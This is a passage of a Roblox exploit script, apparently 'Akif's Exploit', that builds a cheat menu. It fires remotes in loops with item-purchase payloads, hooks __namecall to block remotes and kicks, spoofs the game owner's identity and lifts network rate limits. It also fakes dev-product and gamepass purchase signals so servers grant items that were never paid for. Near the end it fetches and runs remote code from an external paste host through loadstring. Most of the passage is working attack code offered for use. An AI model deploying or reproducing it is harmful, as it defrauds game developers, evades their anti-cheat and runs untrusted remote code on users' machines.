                                                                                u171('loadstring(`game:GetService("MarketplaceService"):PromptPurchase(game.Players.' .. tostring(game.Players.LocalPlayer) .. ', ' .. tostring(_limitedidforfiringremotewithakif) .. ')`)()', true)
                                                                            end
                                                                        else
                                                                            u171('game:GetService("MarketplaceService"):PromptPurchase(game.Players.' .. tostring(game.Players.LocalPlayer) .. ', ' .. tostring(_limitedidforfiringremotewithakif) .. ')', true)
                                                                        end
                                                                    else
                                                                        u171(true, true)
                                                                    end
                                                                else
                                                                    u180(_limitedidforfiringremotewithakif, true, true)
                                                                end
                                                            else
                                                                u171('UGC', true)
                                                            end
                                                        else
                                                            u180(game.Players.LocalPlayer, _limitedidforfiringremotewithakif, true)
                                                        end
                                                    else
                                                        u180(_limitedidforfiringremotewithakif, game.Players.LocalPlayer, true)
                                                    end
                                                else
                                                    u171(_limitedidforfiringremotewithakif, true)
                                                end
                                            else
                                                u171(tostring(game.Players.LocalPlayer), true)
                                            end
                                        else
                                            u171(game.Players.LocalPlayer, true)
                                        end
                                    else
                                        local v191 = {}
                                        local v192 = {
                                            {
                                                Id = tostring(_limitedidforfiringremotewithakif),
                                                Type = Enum.MarketplaceProductType.AvatarAsset,
                                            },
                                        }

                                        v191[1] = v192
                                        v191[2] = {}

                                        u171(v191, true)
                                    end
                                else
                                    local v193 = {}
                                    local v194 = {
                                        {
                                            Id = tostring(_limitedidforfiringremotewithakif),
                                            Type = Enum.MarketplaceProductType.AvatarAsset,
                                        },
                                    }

                                    v193[1] = v194
                                    v193[2] = {}

                                    u188(v193, true)
                                end
                            else
                                u171(' ', true)
                            end
                        else
                            u46:Notification('Error', "You must put a Limited Item ID at the first textbox before firing... Or just set it to blank if you're using this not for the purpose of UGC hunting.", 'Okay!')
                        end
                    end)

                    getgenv().LoopFiringRemotes = false

                    _Remotes:Toggle('Loop Fire All Remotes', false, function(p195)
                        getgenv().LoopFiringRemotes = p195

                        if not getgenv().limitedidforfiringremotewithakif then
                            u46:Notification('Error', "You must put a Limited Item ID at the first textbox before firing... Or just set it to blank if you're using this not for the purpose of UGC hunting. Loop ongoing.", 'Okay!')
                        end

                        while getgenv().LoopFiringRemotes == true and task.wait() do
                            local _limitedidforfiringremotewithakif2 = getgenv().limitedidforfiringremotewithakif

                            if getgenv().RemoteFireMethod ~= 'No Arguments/Blank' then
                                if getgenv().RemoteFireMethod ~= 'Bulk Purchase Function 1' then
                                    if getgenv().RemoteFireMethod ~= 'Bulk Purchase Function 2' then
                                        if getgenv().RemoteFireMethod ~= 'LocalPlayer' then
                                            if getgenv().RemoteFireMethod ~= 'Your Username' then
                                                if getgenv().RemoteFireMethod ~= 'UGC Item ID' then
                                                    if getgenv().RemoteFireMethod ~= 'UGC Item ID, LocalPlayer' then
                                                        if getgenv().RemoteFireMethod ~= 'LocalPlayer, UGC Item ID' then
                                                            if getgenv().RemoteFireMethod ~= "'UGC' as a string" then
                                                                if getgenv().RemoteFireMethod ~= "UGC Item ID, 'true' boolean" then
                                                                    if getgenv().RemoteFireMethod ~= "'true' boolean" then
                                                                        if getgenv().RemoteFireMethod ~= 'literal lua code to prompt item' then
                                                                            if getgenv().RemoteFireMethod == 'loadstring prompt item' then
                                                                                u171('loadstring(`game:GetService("MarketplaceService"):PromptPurchase(game.Players.' .. tostring(game.Players.LocalPlayer) .. ', ' .. tostring(_limitedidforfiringremotewithakif2) .. ')`)()', false)
                                                                            end
                                                                        else
                                                                            u171('game:GetService("MarketplaceService"):PromptPurchase(game.Players.' .. tostring(game.Players.LocalPlayer) .. ', ' .. tostring(_limitedidforfiringremotewithakif2) .. ')', false)
                                                                        end
                                                                    else
                                                                        u171(true, false)
                                                                    end
                                                                else
                                                                    u180(_limitedidforfiringremotewithakif2, true, false)
                                                                end
                                                            else
                                                                u171('UGC', false)
                                                            end
                                                        else
                                                            u180(game.Players.LocalPlayer, _limitedidforfiringremotewithakif2, false)
                                                        end
                                                    else
                                                        u180(_limitedidforfiringremotewithakif2, game.Players.LocalPlayer, false)
                                                    end
                                                else
                                                    u171(_limitedidforfiringremotewithakif2, false)
                                                end
                                            else
                                                u171(tostring(game.Players.LocalPlayer), false)
                                            end
                                        else
                                            u171(game.Players.LocalPlayer, false)
                                        end
                                    else
                                        local v197 = {
                                            {
                                                {
                                                    Id = tostring(_limitedidforfiringremotewithakif2),
                                                    Type = Enum.MarketplaceProductType.AvatarAsset,
                                                },
                                            },
                                            {},
                                        }

                                        u171(v197, false)
                                    end
                                else
                                    local v198 = {
                                        {
                                            {
                                                Id = tostring(_limitedidforfiringremotewithakif2),
                                                Type = Enum.MarketplaceProductType.AvatarAsset,
                                            },
                                        },
                                        {},
                                    }

                                    u188(v198, false)
                                end
                            else
                                u171(' ', false)
                            end
                        end
                    end)
                    _Remotes:Seperator()
                    _Remotes:Label('\nThis will block client communication with the server.\nUseful for bypassing clientsided anticheats!\n')
                    _Remotes:Toggle('Block All RemoteEvents and RemoteFunctions', false, function(p199)
                        if p199 then
                            local u200 = {
                                'FireServer',
                                'fireserver',
                                'InvokeServer',
                                'invokeserver',
                                'Fire',
                                'fire',
                                'Invoke',
                                'invoke',
                            }

                            getgenv().Toggleblock = true

                            local u201 = nil

                            u201 = hookmetamethod(game, '__namecall', newcclosure(function(...)
                                if not (table.find(u200, getnamecallmethod()) and (Toggle and ...)) then
                                    return u201(...)
                                end
                            end))
                        else
                            getgenv().Toggleblock = false
                        end
                    end)
                    _Remotes:Seperator()
                    _Remotes:Button('Print All Remotes (Includes Path)', function()
                        local v202, v203, v204 = pairs(game:GetDescendants())

                        while true do
                            local v205

                            v204, v205 = v202(v203, v204)

                            if v204 == nil then
                                break
                            end
                            if v205:IsA('RemoteEvent') then
                                print('RemoteEvent: ' .. v205:GetFullName())
                            elseif v205:IsA('RemoteFunction') then
                                print('RemoteFunction: ' .. v205:GetFullName())
                            elseif v205:IsA('UnreliableRemoteEvent') then
                                print('UnreliableRemoteEvent: ' .. v205:GetFullName())
                            end
                        end

                        u46:Notification('Success', "Check console by clicking F9 or typing '/console' in the chat.", 'Okay!')

                        if getgenv().openConsole == true then
                            inputlink.press(Enum.KeyCode.F9)
                        end
                    end)
                end
                if getgenv().akifConfig.Games then
                    local _Games = _AkifsExploit:Channel('Games')
                    local u207 = false

                    _Games:Toggle('Inject Anti Kick on Teleport', false, function(p208)
                        if p208 then
                            u207 = true
                        else
                            u207 = false
                        end
                    end)

                    local u209 = 'Teleport'

                    _Games:Dropdown('What to do with Subplace', {
                        'Teleport',
                        'Copy Script',
                        'Copy Game Link',
                    }, function(p210)
                        u209 = p210
                    end)

                    u209 = 'Teleport'

                    _Games:Label('\nBelow is a list of subplaces of this game.\nChoose the one that you want to be teleported into!')

                    local v211 = u28:GetGamePlacesAsync()
                    local u212 = u207
                    local u213 = u209
                    local u214 = {}
                    local u215 = {}

                    while true do
                        local v216, v217, v218 = v211:GetCurrentPage()

                        while true do
                            local v219

                            v218, v219 = v216(v217, v218)

                            if v218 == nil then
                                break
                            end

                            table.insert(u214, v219.Name)
                            table.insert(u215, v219.PlaceId)
                        end

                        if v211.IsFinished then
                            break
                        end

                        v211:AdvanceToNextPageAsync()
                    end

                    _Games:Dropdown('Subplace/Hidden Games List', u214, function(p220)
                        local v221, v222, v223 = ipairs(u214)
                        local v224 = nil

                        while true do
                            local v225

                            v223, v225 = v221(v222, v223)

                            if v223 == nil then
                                v223 = v224

                                break
                            end
                            if v225 == p220 then
                                break
                            end
                        end

                        if v223 then
                            local v226 = u215[v223]

                            if u213 ~= 'Teleport' then
                                if u213 ~= 'Copy Script' then
                                    if u213 == 'Copy Game Link' then
                                        u8("-- This Script was Generated by Akif's Exploit (Redblue Maintained) Script\n https://www.roblox.com/games/" .. tostring(PlaceId))
                                    end
                                else
                                    u8("-- This Script was Generated by Akif's Exploit (Redblue Maintained) Script \n game:GetService('TeleportService'):Teleport(" .. tostring(v226) .. ', LocalPlayer)')
                                end
                            else
                                u46:Notification('Teleporting', 'Teleporting to...\n' .. p220 .. '\nGame ID: ' .. v226, 'Okay!')

                                if u212 then
                                    pcall(function()
                                        u7('local kick; kick = hookmetamethod(game, "__namecall", function(obj, ...) local args = {...} local method = getnamecallmethod() if method == "Kick" then if args[1] then print("...") end return nil end return kick(obj, unpack(args)) end)')
                                    end)
                                    u29:Teleport(v226, u44.LocalPlayer)
                                else
                                    u29:Teleport(v226, u44.LocalPlayer)
                                end
                            end
                        else
                            u46:Notification('Error', "Place not found... Well this shouldn't have happened. WTF.", 'Okay!')
                        end
                    end)
                    _Games:Label('If you only see the main game, no other subplaces found.')
                    _Games:Seperator()
                    _Games:Textbox('Pause gameplay for a specified amount of time.', 'How long do you want to pause the game for? (In seconds)', true, function(p227)
                        local v228 = tonumber(p227)

                        if type(v228) ~= 'number' then
                            u46:Notification('Error', 'You must enter a number. (In seconds)', 'Okay!')
                        else
                            u44.LocalPlayer.GameplayPaused = true

                            task.wait()

                            u44.LocalPlayer.GameplayPaused = false

                            task.wait()

                            u44.LocalPlayer.GameplayPaused = true

                            task.wait(v228)

                            u44.LocalPlayer.GameplayPaused = false
                        end
                    end)
                    _Games:Label('Pausing the gameplay will overlay everything,\nEvery UI becomes unclickable.')
                    _Games:Seperator()
                    _Games:Toggle('Force Full Bright Lighting', false, function()
                        u27.Brightness = 2
                        u27.ClockTime = 14
                        u27.FogEnd = 100000
                        u27.GlobalShadows = false
                        u27.OutdoorAmbient = Color3.fromRGB(128, 128, 128)
                    end)
                    _Games:Button('Teleport to Smallest Server', function()
                        local _PlaceId = game.PlaceId
                        local u230 = 'https://games.roblox.com/v1/games/' .. _PlaceId .. '/servers/Public?sortOrder=Asc&limit=100'

                        function ListServers(p231)
                            local v232 = game:HttpGet(u230 .. (p231 and '&cursor=' .. p231 or ''))

                            return HttpService:JSONDecode(v232)
                        end

                        local v233 = nil

                        repeat
                            local v234 = ListServers(v233)
                            local v235 = v234.data[1]

                            v233 = v234.nextPageCursor
                        until v235

                        u46:Notification('Teleporting', 'Teleporting to...\n' .. game.PlaceId .. '\nJob ID: ' .. v235.id, 'Okay!')

                        if u212 then
                            pcall(function()
                                u7('local kick; kick = hookmetamethod(game, "__namecall", function(obj, ...) local args = {...} local method = getnamecallmethod() if method == "Kick" then if args[1] then print("...") end return nil end return kick(obj, unpack(args)) end)')
                            end)
                            u29:TeleportToPlaceInstance(_PlaceId, v235.id, game.Players.LocalPlayer)
                        else
                            u29:TeleportToPlaceInstance(_PlaceId, v235.id, game.Players.LocalPlayer)
                        end
                    end)
                    _Games:Button('Force Close Roblox App', function()
                        game:Shutdown()
                    end)
                    _Games:Label("Current Game's Place ID:\n" .. game.PlaceId)
                    _Games:Label("Current Game's Universe ID:\n" .. game.GameId)
                    _Games:Label("Current Game's Job ID: \n" .. game.JobId)
                end
                if getgenv().akifConfig.Players then
                    local _Players = _AkifsExploit:Channel('Players')
                    local v237 = _Players

                    _Players.Label(v237, '\nUses SetLocalPlayerInfo() to change your info!')

                    local v238 = _Players

                    _Players.Textbox(v238, 'Spoof as player with User ID (Client)', 'Enter your new User ID...', false, function(p239)
                        local v240 = tonumber(p239)

                        if type(v240) ~= 'number' then
                            u46:Notification('Failed', 'Please put a correct User ID.', 'Okay!')
                        else
                            local v241 = u44:GetNameFromUserIdAsync(v240)

                            u44:SetLocalPlayerInfo(v240, v241, v241, Enum.MembershipType.Premium, false)
                            u46:Notification('Success', 'You are now ' .. v241 .. '! (' .. v240 .. ')', 'Okay!')
                        end
                    end)

                    local v242 = _Players

                    _Players.Button(v242, 'Spoof yourself as the Game Owner', function()
                        local v243 = u44:GetNameFromUserIdAsync(tonumber(game.CreatorId))

                        u44:SetLocalPlayerInfo(game.CreatorId, v243, v243, Enum.MembershipType.Premium, false)
                        u46:Notification('Success', 'You are now ' .. v243 .. '! (' .. game.CreatorId .. ')', 'Okay!')
                    end)

                    local v244 = _Players

                    _Players.Seperator(v244)

                    local v245 = _Players

                    _Players.Toggle(v245, 'Auto Hide Other Players', false, function(p246)
                        if p246 then
                            local v247 = {}

                            while task.wait(0.1) do
                                local v248 = u44:GetPlayers()
                                local _LocalPlayer = u44.LocalPlayer
                                local v250, v251, v252 = ipairs(v248)
                                local v253 = {}

                                while true do
                                    local v254

                                    v252, v254 = v250(v251, v252)

                                    if v252 == nil then
                                        break
                                    end
                                    if v254 ~= _LocalPlayer then
                                        table.insert(v253, v254.Name)

                                        if not v247[v254.Name] then
                                            v247[v254.Name] = true
                                        end
                                    end
                                end

                                local v255, v256, v257 = pairs(v247)

                                while true do
                                    local v258

                                    v257, v258 = v255(v256, v257)

                                    if v257 == nil then
                                        break
                                    end
                                    if not table.find(v253, v257) then
                                        v247[v257] = nil
                                    end
                                end

                                local v259 = game.Workspace:GetChildren()
                                local v260, v261, v262 = ipairs(v259)

                                while true do
                                    local v263

                                    v262, v263 = v260(v261, v262)

                                    if v262 == nil then
                                        break
                                    end
                                    if v263:IsA('Model') and v247[v263.Name] then
                                        v263:Destroy()
                                    end
                                end

                                if Visit:FindFirstChild('Part') then
                                    break
                                end
                            end
                        else
                            local _Part3 = Instance.new('Part')

                            _Part3.Parent = Visit

                            task.wait(0.2)
                            _Part3:Destroy()
                        end
                    end)

                    local v265 = _Players

                    _Players.Toggle(v265, 'Show Hidden GUIs of LocalPlayer', false, function(p266)
                        if p266 then
                            guis = {}

                            local v267, v268, v269 = pairs(u44.LocalPlayer:FindFirstChildWhichIsA('PlayerGui'):GetDescendants())

                            while true do
                                local v270

                                v269, v270 = v267(v268, v269)

                                if v269 == nil then
                                    break
                                end
                                if (v270:IsA('Frame') or (v270:IsA('ImageLabel') or v270:IsA('ScrollingFrame'))) and not v270.Visible then
                                    v270.Visible = true

                                    if not FindInTable(guis, v270) then
                                        table.insert(guis, v270)
                                    end
                                end
                            end
                        elseif not p266 then
                            local v271, v272, v273 = pairs(guis)

                            while true do
                                local v274

                                v273, v274 = v271(v272, v273)

                                if v273 == nil then
                                    break
                                end

                                v274.Visible = false
                            end

                            guis = {}
                        end
                    end)

                    local v275 = _Players

                    _Players.Toggle(v275, 'Anti AFK', false, function(p276)
                        if p276 then
                            u44.LocalPlayer.Idled:connect(function()
                                u25:CaptureController()
                                u25:ClickButton2(Vector2.new())
                            end)
                        end
                    end)

                    local u277 = nil
                    local v278 = _Players

                    _Players.Seperator(v278)

                    local v279 = _Players

                    _Players.Button(v279, 'Create Waypoint at Current Position', function()
                        if u44.LocalPlayer.Character:FindFirstChild('HumanoidRootPart') then
                            getgenv().pos = u44.LocalPlayer.Character.HumanoidRootPart.Position

                            u46:Notification('Success', 'Created waypoint at ' .. tostring(getgenv().pos), 'Okay!')

                            if not getgenv().addeduis then
                                _Players:Button('Teleport to Saved Waypoint', function()
                                    u44.LocalPlayer.Character:MoveTo(getgenv().pos)
                                end)
                                _Players:Button('Set Spawnpoint to Saved Waypoint', function()
                                    u277 = u44.LocalPlayer.CharacterAdded:Connect(function()
                                        u44.LocalPlayer.Character:MoveTo(getgenv().pos)
                                    end)

                                    _Players:Button('Delete Spawnpoint at Saved Waypoint', function()
                                        u277:Disconnect()
                                    end)
                                end)
                                _Players:Button('Delete Saved Waypoint', function()
                                    getgenv().pos = nil
                                end)

                                getgenv().addeduis = true
                            end
                        else
                            u46:Notification('Failure', 'HumanoidRootPart is missing from character', 'Okay!')

                            return
                        end
                    end)
                end
                if getgenv().akifConfig.Network then
                    local _Network2 = _AkifsExploit:Channel('Network')

                    _Network2:Label('\nThis can bypass rate limits when firing remotes!')
                    _Network2:Textbox('KBPS Limit', 'Type a big number to have no limit...', true, function(p281)
                        local v282 = tonumber(p281)

                        if type(v282) ~= 'number' then
                            u46:Notification('Hold up!', 'KBPS Limit must be a number.', 'Okay!')
                        else
                            u24:SetOutgoingKBPSLimit(v282)
                            u46:Notification('Success!', 'KBPS Limit has been set to ' .. tostring(v282), 'Okay!')
                        end
                    end)
                    _Network2:Seperator()
                    _Network2:Label('Simulates lag/delay from client -> server.')
                    _Network2:Dropdown('Delay Intensiveness', {
                        'Normal',
                        'Mild',
                        'Medium',
                        'Severe',
                        'No Connection',
                    }, function(p283)
                        print(p283)

                        if p283 == 'Normal' then
                            _Network.IncomingReplicationLag = 0
                        elseif p283 == 'Mild' then
                            _Network.IncomingReplicationLag = 1
                        elseif p283 == 'Medium' then
                            _Network.IncomingReplicationLag = 2
                        elseif p283 == 'Severe' then
                            _Network.IncomingReplicationLag = 3
                        elseif p283 == 'No Connection' then
                            _Network.IncomingReplicationLag = 10
                        end
                    end)
                    _Network2:Seperator()
                    _Network2:Button('Show Average Client -> Server Ping', function()
                        u46:Notification('Average Ping', math.round(u44.LocalPlayer:GetNetworkPing() * 1000) .. 'ms', 'Okay!')
                    end)
                end
                if getgenv().akifConfig['Input Automations'] then
                    local _InputAutomations = _AkifsExploit:Channel('Input Automations')

                    _InputAutomations:Toggle('Auto Use Tools in Inventory', false, function(p285)
                        if p285 then
                            local _LocalPlayer2 = u44.LocalPlayer

                            getgenv().firetools = true

                            spawn(function()
                                while wait() and firetools do
                                    pcall(function()
                                        local _Tool = _LocalPlayer2.Backpack:FindFirstChildWhichIsA('Tool')

                                        if not _LocalPlayer2.Character:FindFirstChildWhichIsA('Tool') then
                                            _LocalPlayer2.Character:FindFirstChildWhichIsA('Humanoid'):EquipTool(_Tool)
                                        end
                                        if _LocalPlayer2.Character:FindFirstChildWhichIsA('Tool') then
                                            _LocalPlayer2.Character:FindFirstChildWhichIsA('Tool'):Activate()
                                        end
                                    end)
                                end
                            end)
                        elseif not p285 then
                            getgenv().firetools = false
                        end
                    end)
                    _InputAutomations:Toggle('Auto Grab All Dropped Tools', false, function(p288)
                        if p288 then
                            local v289, v290, v291 = pairs(workspace:GetChildren())

                            while true do
                                local v292

                                v291, v292 = v289(v290, v291)

                                if v291 == nil then
                                    break
                                end
                                if u44.LocalPlayer.Character:FindFirstChild('Humanoid') and (v292:IsA('BackpackItem') and v292:FindFirstChild('Handle')) then
                                    u44.LocalPlayer.Character:FindFirstChildWhichIsA('Humanoid'):EquipTool(v292)
                                end
                            end

                            if getgenv().connected then
                                getgenv().connected:Disconnect()
                            end

                            getgenv().connected = workspace.ChildAdded:Connect(function(p293)
                                if u44.LocalPlayer.Character:FindFirstChild('Humanoid') and (p293:IsA('BackpackItem') and p293:FindFirstChild('Handle')) then
                                    u44.LocalPlayer.Character:FindFirstChildWhichIsA('Humanoid'):EquipTool(p293)
                                end
                            end)
                        elseif not p288 and getgenv().connected then
                            getgenv().connected:Disconnect()
                        end
                    end)
                    _InputAutomations:Toggle('Infinite ProximityPrompt Range', false, function(p294)
                        if p294 then
                            u26.MaxPromptsVisible = math.huge

                            local v295, v296, v297 = pairs(workspace:GetDescendants())

                            while true do
                                local v298

                                v297, v298 = v295(v296, v297)

                                if v297 == nil then
                                    break
                                end
                                if v298:IsA('ProximityPrompt') then
                                    v298.MaxActivationDistance = math.huge
                                end
                            end
                        elseif not p294 then
                            u26.MaxPromptsVisible = 16

                            local v299, v300, v301 = pairs(workspace:GetDescendants())

                            while true do
                                local v302

                                v301, v302 = v299(v300, v301)

                                if v301 == nil then
                                    break
                                end
                                if v302:IsA('ProximityPrompt') then
                                    v302.MaxActivationDistance = 10
                                end
                            end
                        end
                    end)
                    _InputAutomations:Toggle('Instant ProximityPrompt', false, function(p303)
                        local v304 = nil

                        if p303 then
                            task.wait()
                            u26.PromptButtonHoldBegan:Connect(function(p305)
                                pcall(function()
                                    fireproximityprompt(p305)
                                end)
                            end)
                        elseif not p303 and v304 ~= nil then
                            v304:Disconnect()
                        end
                    end)
                    _InputAutomations:Button('Equip All Tools', function()
                        local v306, v307, v308 = pairs(u44.LocalPlayer.Backpack:GetChildren())

                        while true do
                            local v309

                            v308, v309 = v306(v307, v308)

                            if v308 == nil then
                                break
                            end
                            if v309:IsA('Tool') then
                                v309.Parent = u44.LocalPlayer.Character
                            end
                        end
                    end)
                    _InputAutomations:Button('Force Drop Tool', function()
                        local v310, v311, v312 = pairs(u44.LocalPlayer.Character:GetChildren())

                        while true do
                            local v313

                            v312, v313 = v310(v311, v312)

                            if v312 == nil then
                                break
                            end
                            if v313:IsA('Tool') then
                                v313.Parent = workspace
                            end
                        end
                    end)
                    _InputAutomations:Seperator()
                    _InputAutomations:Button('Fire All ClickDetectors', function()
                        local v314, v315, v316 = ipairs(workspace:GetDescendants())

                        while true do
                            local u317

                            v316, u317 = v314(v315, v316)

                            if v316 == nil then
                                break
                            end
                            if u317:IsA('ClickDetector') then
                                u317.MaxActivationDistance = math.huge

                                pcall(function()
                                    fireclickdetector(u317)
                                end)
                            end
                        end
                    end)
                    _InputAutomations:Button('Fire All TouchInterests', function()
                        local v318, v319, v320 = ipairs(workspace:GetDescendants())

                        while true do
                            local v321

                            v320, v321 = v318(v319, v320)

                            if v320 == nil then
                                break
                            end
                            if v321:IsA('TouchTransmitter') then
                                u40(v321)
                            end
                        end
                    end)
                    _InputAutomations:Button('Fire All ProximityPrompts', function()
                        local v322, v323, v324 = ipairs(workspace:GetDescendants())

                        while true do
                            local u325

                            v324, u325 = v322(v323, v324)

                            if v324 == nil then
                                break
                            end
                            if u325:IsA('ProximityPrompt') then
                                pcall(function()
                                    fireproximityprompt(u325)
                                end)
                            end
                        end
                    end)
                end
                if getgenv().akifConfig['Purchase Exploits'] then
                    local _PurchaseExploits = _AkifsExploit:Channel('Purchase Exploits')
                    local v327 = game:GetService('HttpService'):JSONDecode(game:HttpGet('https://apis.roblox.com/developer-products/v1/developer-products/list?universeId=' .. game.GameId .. '&page=1'))
                    local u328 = {}
                    local u329 = {}

                    if type(v327.DeveloperProducts) == 'nil' then
                        table.insert(u328, ' ')
                    end

                    pcall(function()
                        local v330 = 1
                        local v331 = game:HttpGet('https://apis.roblox.com/developer-products/v1/developer-products/list?universeId=' .. tostring(game.GameId) .. '&page=' .. tostring(v330))
                        local v332 = game:GetService('HttpService'):JSONDecode(v331)
                        local _DeveloperProducts = v332.DeveloperProducts

                        print('Page ' .. v330 .. ':')

                        local v334, v335, v336 = pairs(_DeveloperProducts)

                        while true do
                            local v337

                            v336, v337 = v334(v335, v336)

                            if v336 == nil then
                                break
                            end

                            table.insert(u328, v337.Name)
                            table.insert(u329, v337.ProductId)
                        end

                        v330 = v330 + 1

                        if v332.FinalPage then
                            return
                        end
                    end)
                    _PurchaseExploits:Label('Fake Purchaser!\nThis tricks server that you bought a DevProduct!')
                    _PurchaseExploits:Label('Only works in some games...')

                    local u338 = nil

                    _PurchaseExploits:Dropdown('Below is a list of all DevProducts in this game!', u328, function(p339)
                        u338 = nil

                        local v340, v341, v342 = ipairs(u328)

                        while true do
                            local v343

                            v342, v343 = v340(v341, v342)

                            if v342 == nil then
                                break
                            end
                            if v343 == p339 then
                                u338 = v342

                                break
                            end
                        end
                    end)

                    getgenv().akiflooppurchases = false

                    _PurchaseExploits:Label('If nothing shows above, no DevProducts found.')
                    _PurchaseExploits:Toggle('Loop Selected Dev Product', false, function(p344)
                        getgenv().akiflooppurchases = p344

                        while getgenv().akiflooppurchases == true and task.wait() do
                            if u338 then
                                local u345 = u329[u338]

                                pcall(function()
                                    stealth_call('MarketplaceService:SignalPromptProductPurchaseFinished(game.Players.LocalPlayer.UserId, ' .. u345 .. ', true) ')
                                end)
                            end
                        end
                    end)
                    _PurchaseExploits:Button('Fire Selected Dev Product!', function()
                        if u338 then
                            local u346 = u329[u338]

                            pcall(function()
                                stealth_call('MarketplaceService:SignalPromptProductPurchaseFinished(game.Players.LocalPlayer.UserId, ' .. u346 .. ', true) ')
                            end)
                            task.wait(0.2)

                            if Visit:FindFirstChild('LocalScript') then
                                u46:Notification('Success', 'Fired PromptProductPurchaseFinished signal to server with productId: ' .. tostring(u346), 'Okay!')
                                Visit:FindFirstChild('LocalScript'):Destroy()
                            else
                                u46:Notification('Error', 'Your executor blocked function SignalPromptProductPurchaseFinished.', 'Okay!')
                            end
                        else
                            u46:Notification('Error', "Something went wrong but I don't know what.", 'Okay!')
                        end
                    end)
                    _PurchaseExploits:Button('Fire All Dev Products', function()
                        getrenv()._set = u9(u10)

                        local v347 = tick()
                        local v348, v349, v350 = pairs(u329)

                        while true do
                            local u351

                            v350, u351 = v348(v349, v350)

                            if v350 == nil then
                                break
                            end

                            task.spawn(function()
                                pcall(function()
                                    stealth_call('MarketplaceService:SignalPromptProductPurchaseFinished(game.Players.LocalPlayer.UserId, ' .. u351 .. ', true) ')
                                end)
                            end)
                            task.wait()
                        end

                        local v352 = tick() - v347

                        u46:Notification('Attempt', 'Fired All Dev Products! Took ' .. tostring(v352) .. ' Seconds!', 'Okay!')
                    end)

                    getgenv().akiflooppurchases2 = false

                    _PurchaseExploits:Toggle('Loop All Dev Products', false, function(p353)
                        getgenv().akiflooppurchases2 = p353

                        while getgenv().akiflooppurchases2 == true and task.wait() do
                            local v354, v355, v356 = pairs(u329)

                            while true do
                                local u357

                                v356, u357 = v354(v355, v356)

                                if v356 == nil then
                                    break
                                end

                                task.spawn(function()
                                    pcall(function()
                                        stealth_call('MarketplaceService:SignalPromptProductPurchaseFinished(game.Players.LocalPlayer.UserId, ' .. u357 .. ', true) ')
                                    end)
                                end)
                                task.wait()
                            end
                        end
                    end)
                    _PurchaseExploits:Seperator()
                    _PurchaseExploits:Label('Pretty much the same as the one above but for gamepass')

                    local v358 = game.HttpService:JSONDecode(game:HttpGet('https://games.roblox.com/v1/games/' .. game.GameId .. '/game-passes?limit=100&sortOrder=1'))
                    local v359, v360, v361 = pairs(v358.data)
                    local u362 = {}
                    local u363 = {}

                    while true do
                        local v364

                        v361, v364 = v359(v360, v361)

                        if v361 == nil then
                            break
                        end

                        table.insert(u362, v364.name)
                        table.insert(u363, v364.id)
                    end

                    local u365 = nil

                    _PurchaseExploits:Dropdown('Below is a list of all GamePass in this game!', u362, function(p366)
                        local v367, v368, v369 = ipairs(u362)

                        while true do
                            local v370

                            v369, v370 = v367(v368, v369)

                            if v369 == nil then
                                break
                            end
                            if v370 == p366 then
                                u365 = u363[v369]

                                break
                            end
                        end
                    end)
                    _PurchaseExploits:Label('If nothing shows above, no GamePass found.')
                    _PurchaseExploits:Button('Fire Selected Gamepass', function()
                        if u365 then
                            pcall(function()
                                stealth_call('MarketplaceService:SignalPromptGamePassPurchaseFinished(game.Players.LocalPlayer, ' .. tostring(u365) .. ', true)')
                            end)
                            task.wait(0.2)

                            if Visit:FindFirstChild('LocalScript') then
                                u46:Notification('Success', 'Fired PromptProductGamePassPurchaseFinished signal to server with productId: ' .. tostring(u365), 'Okay!')
                                Visit:FindFirstChild('LocalScript'):Destroy()
                            else
                                u46:Notification('Error', 'Your executor blocked function SignalPromptGamePassPurchaseFinished.', 'Okay!')
                            end
                        else
                            u46:Notification('Error', "Something went wrong but I don't know what.", 'Okay!')
                        end
                    end)
                    _PurchaseExploits:Seperator()
                    _PurchaseExploits:Label('Signals to server that an item purchase failed.')
                    _PurchaseExploits:Label('This can trick servers to reprompt an item!')

                    local u371 = false

                    _PurchaseExploits:Toggle('Item Purchase Success Return Value', u371, function(p372)
                        u371 = p372
                    end)
                    _PurchaseExploits:Textbox('Item ID of the UGC item', 'Enter the Item ID...', false, function(p373)
                        local u374 = tonumber(p373)

                        if type(u374) ~= 'number' then
                            u46:Notification('Error', "That's... Not an Item ID.", 'Okay!')
                        else
                            pcall(function()
                                stealth_call('MarketplaceService:SignalPromptPurchaseFinished(game.Players.LocalPlayer, ' .. u374 .. ', false) MarketplaceService:SignalPromptPurchaseFinished(game.Players.LocalPlayer, ' .. u374 .. ', ' .. tostring(u371)(')'))
                            end)
                            task.wait(0.2)

                            if Visit:FindFirstChild('LocalScript') then
                                u46:Notification('Success', 'Fired signal PromptPurchaseFinished with bool false and productId: ' .. tostring(u374), 'Okay!')
                                Visit:FindFirstChild('LocalScript'):Destroy()
                            else
                                u46:Notification('Error', 'Your executor blocked function SignalPromptPurchaseFinished.', 'Okay!')
                            end
                        end
                    end)
                    _PurchaseExploits:Seperator()
                end

                getgenv().akifLoaded = true
                getgenv().akifConfig = nil

                pcall(function()
                    if _Message.Text ~= 'Made By Akif' then
                        game.Players.LocalPlayer:Kick()
                        task.spawn(function()
                            task.wait(10)
                            game.Players.LocalPlayer:remove()
                        end)
                    end

                    _Message:Destroy()
                end)

                local u375 = false

                task.spawn(function()
                    local v376, v377, v378 = pairs(game:GetDescendants())

                    while true do
                        local v379

                        v378, v379 = v376(v377, v378)

                        if v378 == nil then
                            break
                        end
                        if u375 then
                            return
                        end
                        if string.find(v379.Name:upper(), 'ADONIS') or v379:IsA('ImageButton') and v379.Image == 'rbxassetid://357249130' then
                            u375 = true

                            u46:Notification('Redblue Adonis Finder', 'There is Adonis in the game, please try !buyitem or !buyasset.', 'Okay.')

                            return
                        end
                    end
                end)
                task.spawn(function()
                    local v380, v381, v382 = pairs(game:GetService('ReplicatedStorage'):GetChildren())

                    while true do
                        local v383

                        v382, v383 = v380(v381, v382)

                        if v382 == nil then
                            break
                        end
                        if u375 then
                            return
                        end
                        if v383:IsA('RemoteEvent') and v383:FindFirstChild('__FUNCTION') then
                            u375 = true

                            u46:Notification('Redblue Adonis Finder', 'There is Adonis in the game, please try !buyitem or !buyasset.', 'Okay.')

                            return
                        end
                    end
                end)

                if getgenv().SentPromptCorePackage == nil then
                    getgenv().SentPromptCorePackage = false
                end

                task.spawn(function()
                    getgenv().realakifversion = loadstring(game:HttpGet('https://embed.fail/p/raw/xr31a35ucr'))()

                    if (getgenv().akif_version == nil or getgenv().akif_version ~= getgenv().realakifversion) and getgenv().SentPromptCorePackage == false then
                        getgenv().SentPromptCorePackage = false

                        PromptLib('Heads Up!', "This script isn't working on all games b!", {
                            {
                                Text = 'Close',
                                LayoutOrder = 2,
